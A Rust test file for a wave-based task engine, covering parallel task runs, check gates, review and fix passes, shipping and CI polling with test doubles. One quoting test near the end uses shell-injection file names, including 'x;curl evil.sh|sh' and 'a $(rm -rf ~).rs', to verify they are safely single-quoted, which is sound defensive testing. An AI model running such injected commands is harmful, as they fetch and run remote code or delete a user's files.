//! 22/01: the wave engine with test doubles for the session, S2 (git), S3 (repo), S4 (CI) and the S1 hooks.

use std::collections::VecDeque;
use std::future::Future;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use futures_util::future::BoxFuture;
use teff_core::ci::{CiError, CiProvider, CiState, RunRef};
use teff_core::config::{Checks, WavesCfg};
use teff_core::git::GitError;
use teff_core::git::waves::{ShipMode, ShipOutcome, WaveRefs};
use teff_core::repo::{PrRef, PrRequest, PrState, RepoClient, RepoError};
use teff_core::workflow::waves::gate::{GateCommands, wave_commands};
use teff_core::workflow::waves::run::{CheckResult, CiOpts, RunSummary, WaveEnv, WaveExec, WaveGitOps, WaveOpts, WaveReview, run_waves};
use teff_core::workflow::waves::view::{WaveBoard, WaveState};
use teff_core::workflow::waves::{CheckOutcome, Wave, WaveHooks, plan_waves};
use teff_core::workflow::{Issue, TaskReport};
use teff_gate::plan::{Plan, TaskPlan};

/// Every wait in these tests is bounded.
async fn within<T>(run: impl Future<Output = T>) -> T {
    tokio::time::timeout(Duration::from_secs(20), run).await.expect("the wave run did not finish in 20 seconds")
}

#[derive(Default)]
struct Log(Mutex<Vec<String>>);

impl Log {
    fn add(&self, line: impl Into<String>) {
        self.0.lock().unwrap().push(line.into());
    }

    fn all(&self) -> Vec<String> {
        self.0.lock().unwrap().clone()
    }

    fn starting(&self, prefix: &str) -> Vec<String> {
        self.all().into_iter().filter(|l| l.starts_with(prefix)).collect()
    }
}

/// The wanted lines appear in this order; other lines may lie between them.
fn in_order(log: &[String], wanted: &[&str]) {
    let mut at = 0;
    for want in wanted {
        match log[at..].iter().position(|l| l == want) {
            Some(i) => at += i + 1,
            None => panic!("`{want}` is not in the log after line {at}:\n{log:#?}"),
        }
    }
}

fn report(ok: bool) -> TaskReport {
    TaskReport { ok, summary: if ok { "ran".into() } else { "broke".into() }, changed: Vec::new(), review: None, gate: None, deferred: Vec::new() }
}

struct Exec {
    log: Arc<Log>,
    active: AtomicUsize,
    peak: AtomicUsize,
    heads: AtomicUsize,
    /// Results of the checks in order; an empty queue passes.
    checks: Mutex<VecDeque<bool>>,
    reviews: Mutex<VecDeque<Result<Option<Vec<Issue>>, String>>>,
    /// Tasks whose first run fails.
    failing: Vec<String>,
    /// The branch the checkout is on.
    branch: String,
}

impl Exec {
    fn new(log: &Arc<Log>) -> Self {
        Exec {
            log: log.clone(),
            active: AtomicUsize::new(0),
            peak: AtomicUsize::new(0),
            heads: AtomicUsize::new(0),
            checks: Mutex::new(VecDeque::new()),
            reviews: Mutex::new(VecDeque::new()),
            failing: Vec::new(),
            branch: String::new(),
        }
    }

    fn checks(self, results: &[bool]) -> Self {
        *self.checks.lock().unwrap() = results.iter().copied().collect();
        self
    }

    fn reviews(self, results: Vec<Result<Option<Vec<Issue>>, String>>) -> Self {
        *self.reviews.lock().unwrap() = results.into_iter().collect();
        self
    }

    fn peak(&self) -> usize {
        self.peak.load(Ordering::SeqCst)
    }
}

impl WaveExec for Exec {
    fn run_task<'a>(&'a self, task: &'a TaskPlan, fix: Option<Vec<String>>) -> BoxFuture<'a, TaskReport> {
        Box::pin(async move {
            match &fix {
                None => self.log.add(format!("run {}", task.id)),
                Some(found) => self.log.add(format!("fix {} {}", task.id, found.len())),
            }
            let now = self.active.fetch_add(1, Ordering::SeqCst) + 1;
            self.peak.fetch_max(now, Ordering::SeqCst);
            tokio::task::yield_now().await;
            self.active.fetch_sub(1, Ordering::SeqCst);
            report(fix.is_some() || !self.failing.contains(&task.id))
        })
    }

    fn task_done<'a>(&'a self, task: &'a TaskPlan, _report: &'a TaskReport) -> BoxFuture<'a, ()> {
        Box::pin(async move { self.log.add(format!("commit {}", task.id)) })
    }

    fn aborted<'a>(&'a self, task: &'a str) -> BoxFuture<'a, ()> {
        Box::pin(async move { self.log.add(format!("aborted {task}")) })
    }

    fn gate_commands<'a>(&'a self, _wave: &'a Wave, _changed: &'a [String]) -> BoxFuture<'a, GateCommands> {
        Box::pin(async { GateCommands { commands: vec!["typecheck".into(), "lint".into()], errors: Vec::new() } })
    }

    fn check<'a>(&'a self, command: &'a str) -> BoxFuture<'a, CheckResult> {
        Box::pin(async move {
            self.log.add(format!("check {command}"));
            let ok = self.checks.lock().unwrap().pop_front().unwrap_or(true);
            CheckResult { ok, detail: if ok { String::new() } else { "it broke".into() } }
        })
    }

    fn changed<'a>(&'a self, _base: &'a str) -> BoxFuture<'a, Vec<String>> {
        Box::pin(async { vec!["src/t2.rs".to_string()] })
    }

    fn head<'a>(&'a self) -> BoxFuture<'a, String> {
        Box::pin(async move { format!("sha{}", self.heads.fetch_add(1, Ordering::SeqCst) + 1) })
    }

    fn review<'a>(&'a self, req: &'a WaveReview<'a>) -> BoxFuture<'a, Result<Option<Vec<Issue>>, String>> {
        Box::pin(async move {
            self.log.add(format!("review {} {}", req.wave.id, req.tasks.len()));
            self.reviews.lock().unwrap().pop_front().unwrap_or(Ok(Some(Vec::new())))
        })
    }

    fn note<'a>(&'a self, text: String) -> BoxFuture<'a, ()> {
        Box::pin(async move { self.log.add(format!("note {text}")) })
    }

    fn error<'a>(&'a self, text: String) -> BoxFuture<'a, ()> {
        Box::pin(async move { self.log.add(format!("error {text}")) })
    }

    fn status<'a>(&'a self, text: String) -> BoxFuture<'a, ()> {
        Box::pin(async move { self.log.add(format!("status {text}")) })
    }

    fn cancelled(&self) -> bool {
        false
    }

    fn push_wave<'a>(&'a self, branches: &'a [String], tag: &'a str) -> BoxFuture<'a, Result<Vec<String>, String>> {
        Box::pin(async move {
            self.log.add(format!("push {} {tag}", branches.join(",")));
            Ok(Vec::new())
        })
    }

    fn branch<'a>(&'a self) -> BoxFuture<'a, String> {
        Box::pin(async move { self.branch.clone() })
    }
}

struct Hooks(Arc<Log>);

impl WaveHooks for Hooks {
    fn on_start(&self, plan: &Plan, wave: &Wave) {
        self.0.add(format!("on_start {} {}", wave.id, plan.tasks.len()));
    }

    fn on_task_done(&self, wave: &Wave, task: &str, passed: bool) {
        self.0.add(format!("on_task_done {} {task} {passed}", wave.id));
    }

    fn on_gate(&self, _plan: &Plan, wave: &Wave, checks: &[CheckOutcome]) {
        self.0.add(format!("on_gate {} {} {}", wave.id, checks.len(), checks.iter().filter(|c| !c.passed).count()));
    }

    fn on_review(&self, wave: &Wave, issues: usize) {
        self.0.add(format!("on_review {} {issues}", wave.id));
    }

    fn on_ship(&self, wave: &Wave, _outcome: &ShipOutcome) {
        self.0.add(format!("on_ship {}", wave.id));
    }
}

struct Repo(Arc<Log>);

impl RepoClient for Repo {
    fn provider(&self) -> &str {
        "double"
    }

    fn open_pr<'a>(&'a self, req: &'a PrRequest) -> BoxFuture<'a, Result<PrRef, RepoError>> {
        Box::pin(async move {
            self.0.add(format!("open_pr {} {}", req.head, req.base));
            Ok(PrRef { number: 7, url: "https://host/pr/7".into() })
        })
    }

    fn pr_status<'a>(&'a self, _pr: &'a PrRef) -> BoxFuture<'a, Result<PrState, RepoError>> {
        Box::pin(async { Ok(PrState::Open) })
    }
}

struct Git {
    log: Arc<Log>,
    repo: Option<Box<dyn RepoClient>>,
}

impl WaveGitOps for Git {
    fn start_wave<'a>(&'a self, wave: &'a Wave) -> BoxFuture<'a, Result<WaveRefs, GitError>> {
        Box::pin(async move {
            self.log.add(format!("start_wave {}", wave.id));
            Ok(WaveRefs { integ: format!("integ/{}", wave.id), base: "main".into(), tag: String::new() })
        })
    }

    fn ship<'a>(&'a self, refs: &'a WaveRefs, mode: ShipMode) -> BoxFuture<'a, Result<ShipOutcome, GitError>> {
        Box::pin(async move {
            self.log.add(format!("ship {} {mode:?}", refs.integ));
            if mode == ShipMode::Pr {
                let req = PrRequest { head: refs.integ.clone(), base: refs.base.clone(), ..Default::default() };
                let pr = self.repo.as_ref().expect("a repo client for the pr mode").open_pr(&req).await.expect("open_pr");
                return Ok(ShipOutcome::PullRequest(pr));
            }
            Ok(ShipOutcome::Merged { sha: "merged".into(), tag: String::new() })
        })
    }
}

struct Ci {
    log: Arc<Log>,
    /// Status polls that answer pending before the real answer.
    pending: AtomicUsize,
    answer: CiState,
}

impl CiProvider for Ci {
    fn provider(&self) -> &str {
        "double"
    }

    fn trigger<'a>(&'a self, git_ref: &'a str) -> BoxFuture<'a, Result<RunRef, CiError>> {
        Box::pin(async move {
            self.log.add(format!("ci trigger {git_ref}"));
            Ok(RunRef { id: "1".into(), url: "https://ci/1".into() })
        })
    }

    fn find<'a>(&'a self, sha: &'a str) -> BoxFuture<'a, Result<Option<RunRef>, CiError>> {
        Box::pin(async move {
            self.log.add(format!("ci find {sha}"));
            Ok(Some(RunRef { id: "1".into(), url: "https://ci/1".into() }))
        })
    }

    fn status<'a>(&'a self, _run: &'a RunRef) -> BoxFuture<'a, Result<CiState, CiError>> {
        Box::pin(async move {
            self.log.add("ci status");
            if self.pending.load(Ordering::SeqCst) > 0 {
                self.pending.fetch_sub(1, Ordering::SeqCst);
                return Ok(CiState::Pending);
            }
            Ok(self.answer.clone())
        })
    }
}

fn task(id: &str, after: &[&str]) -> TaskPlan {
    TaskPlan {
        id: id.into(),
        title: format!("task {id}"),
        steps: vec!["do it".into()],
        write_set: vec![format!("src/{}.rs", id.to_lowercase())],
        verification: vec!["check".into()],
        after: after.iter().map(|s| s.to_string()).collect(),
        ..Default::default()
    }
}

/// Seven tasks: W1 holds T1-T4, W2 holds T5-T7 (each after one of T1-T3).
fn seven() -> Plan {
    let mut tasks: Vec<TaskPlan> = (1..=4).map(|n| task(&format!("T{n}"), &[])).collect();
    tasks.extend([task("T5", &["T1"]), task("T6", &["T2"]), task("T7", &["T3"])]);
    Plan { understanding: "seven tasks".into(), tasks, ..Default::default() }
}

fn opts() -> WaveOpts {
    WaveOpts {
        max_parallel: 2,
        review_per_wave: true,
        ship: Some(ShipMode::MergeNoFf),
        ci: Some(CiOpts { per_plan: false, dispatch: false, timeout: Duration::from_secs(10), poll: Duration::from_millis(10), block: false }),
        ci_before_ship: false,
    }
}

fn ci(log: &Arc<Log>, pending: usize, answer: CiState) -> Ci {
    Ci { log: log.clone(), pending: AtomicUsize::new(pending), answer }
}

fn failed_ci() -> CiState {
    CiState::Failed { url: "https://ci/1".into(), summary: "job unit".into() }
}

fn major_at_t2() -> Issue {
    Issue { severity: "major".into(), location: "src/t2.rs:10".into(), text: "off by one".into() }
}

/// One run of a plan through the engine with the doubles.
struct Case {
    plan: Plan,
    exec: Exec,
    opts: WaveOpts,
    log: Arc<Log>,
    ci: Option<Ci>,
    repo: bool,
    git: bool,
    board: WaveBoard,
}

impl Case {
    fn new(plan: Plan, log: &Arc<Log>, exec: Exec, opts: WaveOpts) -> Self {
        Case { plan, exec, opts, log: log.clone(), ci: None, repo: false, git: true, board: WaveBoard::default() }
    }

    async fn run(&self) -> RunSummary {
        let waves = plan_waves(&self.plan, &WavesCfg { enabled: true, min_units: 1, ..Default::default() }).unwrap();
        let hooks = Hooks(self.log.clone());
        let git = Git { log: self.log.clone(), repo: self.repo.then(|| Box::new(Repo(self.log.clone())) as Box<dyn RepoClient>) };
        let env = WaveEnv {
            plan: &self.plan,
            exec: &self.exec,
            git: self.git.then_some(&git as &dyn WaveGitOps),
            ci: self.ci.as_ref().map(|c| c as &dyn CiProvider),
            hooks: vec![&hooks],
            board: Some(&self.board),
            opts: self.opts.clone(),
        };
        within(run_waves(&waves, &env)).await
    }
}

#[tokio::test]
async fn two_waves_run_gate_review_fix_pass_ship_and_ci_in_order() {
    let log = Arc::new(Log::default());
    let exec = Exec::new(&log).reviews(vec![Ok(Some(vec![major_at_t2()])), Ok(Some(Vec::new()))]);
    let mut case = Case::new(seven(), &log, exec, opts());
    case.ci = Some(ci(&log, 1, CiState::Passed));
    let summary = case.run().await;
    assert_eq!(summary, RunSummary { shipped: vec!["W1".into(), "W2".into()], stopped: None });

    let all = log.all();
    in_order(
        &all,
        &[
            "start_wave W1",
            "on_start W1 7",
            "run T1",
            "run T2",
            "commit T1",
            "on_task_done W1 T1 true",
            "commit T2",
            "run T3",
            "run T4",
            "commit T4",
            "check typecheck",
            "check lint",
            "on_gate W1 2 0",
            "review W1 4",
            "on_review W1 1",
            "fix T2 1",
            "commit T2",
            "check typecheck",
            "check lint",
            "on_gate W1 2 0",
            "ship integ/W1 MergeNoFf",
            "on_ship W1",
            "ci find merged",
            "ci status",
            "ci status",
            "start_wave W2",
            "on_start W2 7",
            "run T5",
            "run T6",
            "run T7",
            "check typecheck",
            "check lint",
            "on_gate W2 2 0",
            "review W2 3",
            "on_review W2 0",
            "ship integ/W2 MergeNoFf",
            "on_ship W2",
            "ci find merged",
            "ci status",
        ],
    );
    // Only the task the issue points at gets a fix pass.
    assert_eq!(log.starting("fix "), ["fix T2 1"]);
    assert_eq!(log.starting("review ").len(), 2);
    assert_eq!(log.starting("ship ").len(), 2);
    // Status notes count the tasks done in the wave and the last one clears the note.
    assert!(all.contains(&"status wave W1 4/4".to_string()) && all.contains(&"status wave W2 3/3".to_string()), "{all:#?}");
    assert_eq!(all.last().unwrap(), "status ");
    assert_eq!(case.board.state_of("W1"), Some(WaveState::Shipped));
    assert_eq!(case.board.state_of("W2"), Some(WaveState::Shipped));
}

#[tokio::test]
async fn the_tasks_of_a_wave_run_side_by_side_up_to_the_limit() {
    for (limit, peak) in [(1usize, 1usize), (2, 2), (4, 4), (8, 4)] {
        let log = Arc::new(Log::default());
        let mut wave_opts = opts();
        wave_opts.max_parallel = limit;
        wave_opts.review_per_wave = false;
        wave_opts.ci = None;
        let case = Case::new(seven(), &log, Exec::new(&log), wave_opts);
        let summary = case.run().await;
        assert!(summary.stopped.is_none(), "{summary:?}");
        assert_eq!(case.exec.peak(), peak, "limit {limit}");
    }
}

#[tokio::test]
async fn a_gate_that_stays_red_after_the_fix_pass_stops_the_plan_and_ships_nothing() {
    let log = Arc::new(Log::default());
    // First gate: typecheck red. After the fix pass: typecheck red again.
    let exec = Exec::new(&log).checks(&[false, true, false, true]);
    let case = Case::new(seven(), &log, exec, opts());
    let summary = case.run().await;
    let (wave, why) = summary.stopped.clone().expect("the plan stops");
    assert_eq!(wave, "W1");
    assert!(why.contains("after the fix pass"), "{why}");
    assert!(summary.shipped.is_empty());
    // The wave's own tasks were all sent back (the gate failure is wave-wide), once.
    assert_eq!(log.starting("fix ").len(), 4);
    assert_eq!(log.starting("check typecheck").len(), 2);
    assert!(log.starting("ship ").is_empty() && log.starting("on_ship").is_empty(), "{:#?}", log.all());
    assert!(log.starting("start_wave W2").is_empty());
    assert!(log.starting("ci ").is_empty());
    for id in ["T5", "T6", "T7"] {
        assert!(log.all().contains(&format!("aborted {id}")), "{id} never ran");
    }
    assert!(log.starting("error ").iter().any(|l| l.contains("wave W1 stopped the plan")));
    assert_eq!(case.board.state_of("W1"), Some(WaveState::Failed));
    assert_eq!(case.board.state_of("W2"), Some(WaveState::Pending));
}

#[tokio::test]
async fn a_red_gate_the_fix_pass_repairs_lets_the_wave_ship() {
    let log = Arc::new(Log::default());
    let exec = Exec::new(&log).checks(&[true, false, true, true]);
    let case = Case::new(seven(), &log, exec, opts());
    let summary = case.run().await;
    assert!(summary.stopped.is_none(), "{summary:?}");
    in_order(&log.all(), &["on_gate W1 2 1", "fix T1 1", "on_gate W1 2 0", "ship integ/W1 MergeNoFf"]);
}

#[tokio::test]
async fn without_a_wave_review_a_red_gate_stops_the_plan_with_no_fix_pass() {
    let log = Arc::new(Log::default());
    let mut wave_opts = opts();
    wave_opts.review_per_wave = false;
    let case = Case::new(seven(), &log, Exec::new(&log).checks(&[false]), wave_opts);
    let summary = case.run().await;
    assert_eq!(summary.stopped.as_ref().map(|s| s.0.as_str()), Some("W1"));
    assert!(log.starting("fix ").is_empty() && log.starting("review ").is_empty() && log.starting("ship ").is_empty());
}

#[tokio::test]
async fn a_failed_task_stops_the_wave_before_its_gate_and_later_batches() {
    let log = Arc::new(Log::default());
    let mut exec = Exec::new(&log);
    exec.failing = vec!["T2".into()];
    let case = Case::new(seven(), &log, exec, opts());
    let summary = case.run().await;
    assert!(summary.stopped.is_some());
    // The first batch (T1, T2) ran; the second (T3, T4) never started, and there was no gate.
    assert_eq!(log.starting("run "), ["run T1", "run T2"]);
    assert!(log.starting("check ").is_empty() && log.starting("ship ").is_empty());
    assert!(log.all().contains(&"on_task_done W1 T2 false".to_string()));
}

#[tokio::test]
async fn a_reviewer_that_errs_twice_stops_the_plan_and_a_missing_reviewer_is_a_note() {
    let log = Arc::new(Log::default());
    let exec = Exec::new(&log).reviews(vec![Err("boom".into()), Err("boom".into())]);
    let summary = Case::new(seven(), &log, exec, opts()).run().await;
    assert!(summary.stopped.as_ref().is_some_and(|s| s.1.contains("erred twice")), "{summary:?}");
    assert_eq!(log.starting("review ").len(), 2);
    assert!(log.starting("ship ").is_empty());

    let log = Arc::new(Log::default());
    let exec = Exec::new(&log).reviews(vec![Ok(None), Ok(None)]);
    let summary = Case::new(seven(), &log, exec, opts()).run().await;
    assert!(summary.stopped.is_none(), "{summary:?}");
    assert!(log.starting("note ").iter().any(|l| l.contains("no reviewer is available")));
}

#[tokio::test]
async fn a_failed_ci_is_a_note_under_warn_and_stops_the_plan_under_block() {
    let log = Arc::new(Log::default());
    let mut warn = Case::new(seven(), &log, Exec::new(&log), opts());
    warn.ci = Some(ci(&log, 0, failed_ci()));
    let summary = warn.run().await;
    assert_eq!(summary.shipped, ["W1", "W2"]);
    assert!(log.starting("note ").iter().any(|l| l.contains("ci: failed: job unit")), "{:#?}", log.all());

    let log = Arc::new(Log::default());
    let mut wave_opts = opts();
    wave_opts.ci.as_mut().unwrap().block = true;
    let mut block = Case::new(seven(), &log, Exec::new(&log), wave_opts);
    block.ci = Some(ci(&log, 0, failed_ci()));
    let summary = block.run().await;
    assert_eq!(summary.stopped.as_ref().map(|s| s.0.as_str()), Some("W1"));
    assert!(summary.stopped.as_ref().unwrap().1.starts_with("ci:"), "{summary:?}");
    assert!(log.starting("start_wave W2").is_empty());
}

#[tokio::test]
async fn a_ci_that_never_finishes_ends_at_the_timeout() {
    let log = Arc::new(Log::default());
    let mut wave_opts = opts();
    {
        let ci_opts = wave_opts.ci.as_mut().unwrap();
        ci_opts.timeout = Duration::from_millis(60);
        ci_opts.block = true;
    }
    let mut case = Case::new(seven(), &log, Exec::new(&log), wave_opts);
    case.ci = Some(ci(&log, usize::MAX, CiState::Passed));
    let summary = case.run().await;
    assert!(summary.stopped.as_ref().is_some_and(|s| s.1.contains("not finished within")), "{summary:?}");
    assert!(log.starting("ci status").len() >= 2, "it polled more than once");
}

#[tokio::test]
async fn ci_dispatch_triggers_the_base_ref_and_ci_before_ship_gates_the_ship() {
    let log = Arc::new(Log::default());
    let mut wave_opts = opts();
    wave_opts.ci.as_mut().unwrap().dispatch = true;
    let mut dispatch = Case::new(seven(), &log, Exec::new(&log), wave_opts);
    dispatch.ci = Some(ci(&log, 0, CiState::Passed));
    dispatch.run().await;
    assert!(log.all().contains(&"ci trigger main".to_string()), "{:#?}", log.all());

    let log = Arc::new(Log::default());
    let mut wave_opts = opts();
    wave_opts.ci_before_ship = true;
    wave_opts.ci.as_mut().unwrap().block = true;
    let mut before = Case::new(seven(), &log, Exec::new(&log), wave_opts);
    before.ci = Some(ci(&log, 0, failed_ci()));
    let summary = before.run().await;
    assert!(summary.stopped.is_some());
    assert!(log.starting("ci find").len() == 1 && log.starting("ship ").is_empty(), "a red ci stops the ship: {:#?}", log.all());
}

#[tokio::test]
async fn per_plan_ci_names_the_last_shipped_ref_and_never_head() {
    // After a local merge the last shipped ref is the base.
    let log = Arc::new(Log::default());
    let mut wave_opts = opts();
    wave_opts.ci = Some(CiOpts { per_plan: true, dispatch: true, timeout: Duration::from_secs(10), poll: Duration::from_millis(10), block: true });
    let mut merged = Case::new(seven(), &log, Exec::new(&log), wave_opts.clone());
    merged.ci = Some(ci(&log, 0, CiState::Passed));
    let summary = merged.run().await;
    assert!(summary.stopped.is_none(), "{summary:?}");
    assert_eq!(log.starting("ci trigger"), ["ci trigger main"], "{:#?}", log.all());

    // With pull requests nothing merged: the last integration branch.
    let log = Arc::new(Log::default());
    wave_opts.ship = Some(ShipMode::Pr);
    let mut pr = Case::new(seven(), &log, Exec::new(&log), wave_opts);
    pr.repo = true;
    pr.ci = Some(ci(&log, 0, CiState::Passed));
    let summary = pr.run().await;
    assert!(summary.stopped.is_none(), "{summary:?}");
    assert_eq!(log.starting("ci trigger"), ["ci trigger integ/W2"], "{:#?}", log.all());
}

#[tokio::test]
async fn without_the_wave_git_flow_ci_uses_the_checkout_branch_or_says_there_is_none() {
    let dispatch = || {
        let mut wave_opts = opts();
        wave_opts.ship = None;
        wave_opts.ci = Some(CiOpts { per_plan: false, dispatch: true, timeout: Duration::from_secs(10), poll: Duration::from_millis(10), block: false });
        wave_opts
    };
    let log = Arc::new(Log::default());
    let mut exec = Exec::new(&log);
    exec.branch = "feat/x".into();
    let mut named = Case::new(seven(), &log, exec, dispatch());
    named.git = false;
    named.ci = Some(ci(&log, 0, CiState::Passed));
    named.run().await;
    assert_eq!(log.starting("ci trigger"), ["ci trigger feat/x", "ci trigger feat/x"], "{:#?}", log.all());

    let log = Arc::new(Log::default());
    let mut nameless = Case::new(seven(), &log, Exec::new(&log), dispatch());
    nameless.git = false;
    nameless.ci = Some(ci(&log, 0, CiState::Passed));
    nameless.run().await;
    assert!(log.starting("ci trigger").is_empty(), "no HEAD is posted: {:#?}", log.all());
    assert!(log.starting("note ").iter().any(|l| l.contains("no branch")), "{:#?}", log.all());
}

#[tokio::test]
async fn ci_before_ship_pushes_the_integration_branch_before_it_looks_for_the_run() {
    let log = Arc::new(Log::default());
    let mut wave_opts = opts();
    wave_opts.ci_before_ship = true;
    let mut case = Case::new(seven(), &log, Exec::new(&log), wave_opts);
    case.ci = Some(ci(&log, 0, CiState::Passed));
    let summary = case.run().await;
    assert!(summary.stopped.is_none(), "{summary:?}");
    in_order(&log.all(), &["push integ/W1 ", "ci find sha2", "ship integ/W1 MergeNoFf"]);
}

#[tokio::test]
async fn the_pr_mode_goes_through_the_repo_client() {
    let log = Arc::new(Log::default());
    let mut wave_opts = opts();
    wave_opts.ship = Some(ShipMode::Pr);
    wave_opts.ci = None;
    let mut case = Case::new(seven(), &log, Exec::new(&log), wave_opts);
    case.repo = true;
    let summary = case.run().await;
    assert!(summary.stopped.is_none(), "{summary:?}");
    in_order(&log.all(), &["ship integ/W1 Pr", "open_pr integ/W1 main", "on_ship W1", "note wave W1: pull request 7 https://host/pr/7"]);
}

#[tokio::test]
async fn without_the_wave_git_flow_nothing_is_started_or_shipped() {
    let log = Arc::new(Log::default());
    let mut wave_opts = opts();
    wave_opts.ship = None;
    wave_opts.ci = None;
    let mut case = Case::new(seven(), &log, Exec::new(&log), wave_opts);
    case.git = false;
    let summary = case.run().await;
    assert_eq!(summary.shipped, ["W1", "W2"]);
    assert!(log.starting("start_wave").is_empty() && log.starting("ship ").is_empty() && log.starting("on_ship").is_empty());
}

/// One value quoted the way the check runner's shell reads it.
fn shell_quoted(value: &str) -> String {
    if cfg!(windows) { format!("'{}'", value.replace('\'', "''")) } else { format!("'{}'", value.replace('\'', "'\"'\"'")) }
}

#[test]
fn changed_files_reach_the_gate_commands_as_single_quoted_arguments() {
    let dir = tempfile::tempdir().unwrap();
    let wave = Wave { id: "W1".into(), tasks: vec!["T1".into()], base_sha: "abc1234".into() };
    let checks = Checks { typecheck: Some("cargo check --workspace".into()), lint: None, test: None, ..Default::default() };
    let changed: Vec<String> = ["a b.rs", "x;curl evil.sh|sh", "a $(rm -rf ~).rs", "tick`.rs", "it's.rs"].iter().map(|s| s.to_string()).collect();
    let cfg = WavesCfg { gate: vec!["cargo fmt --check ${changed.files}".into(), "${cfg.checks.typecheck}".into()], tests: "off".into(), ..Default::default() };
    let built = wave_commands(&cfg, &checks, &wave, "my-plan", &changed, dir.path());
    assert!(built.errors.is_empty(), "{:?}", built.errors);
    let quoted: Vec<String> = changed.iter().map(|c| shell_quoted(c)).collect();
    assert_eq!(built.commands[0], format!("cargo fmt --check {}", quoted.join(" ")));
    assert_eq!(built.commands[1], "cargo check --workspace", "a configured check stays a command, not one argument");
}

#[test]
fn the_wave_gate_renders_templates_skips_empty_entries_and_scopes_the_tests() {
    let dir = tempfile::tempdir().unwrap();
    let wave = Wave { id: "W1".into(), tasks: vec!["T1".into()], base_sha: "abc1234".into() };
    let checks = Checks { typecheck: Some("cargo check".into()), lint: None, test: Some("cargo test".into()), ..Default::default() };
    let render = |cfg: &WavesCfg| wave_commands(cfg, &checks, &wave, "my-plan", &[], dir.path());

    let built = render(&WavesCfg::default());
    assert_eq!(built.commands, ["cargo check", "cargo test --no-fail-fast"], "the empty lint entry is skipped");
    assert!(built.errors.is_empty());

    let no_tests = render(&WavesCfg { tests: "off".into(), ..Default::default() });
    assert_eq!(no_tests.commands, ["cargo check"]);

    let own = render(&WavesCfg { gate: vec!["echo ${wave.id} ${plan.id} ${git.base_sha}".into(), "".into()], tests: "off".into(), ..Default::default() });
    assert_eq!(own.commands, ["echo 'W1' 'my-plan' 'abc1234'"], "values are quoted for the shell that runs them");

    let bad = render(&WavesCfg { gate: vec!["echo ${nope}".into()], tests: "off".into(), ..Default::default() });
    assert!(bad.commands.is_empty());
    assert_eq!(bad.errors.len(), 1);
    assert!(bad.errors[0].contains("unknown variable"), "{:?}", bad.errors);
}
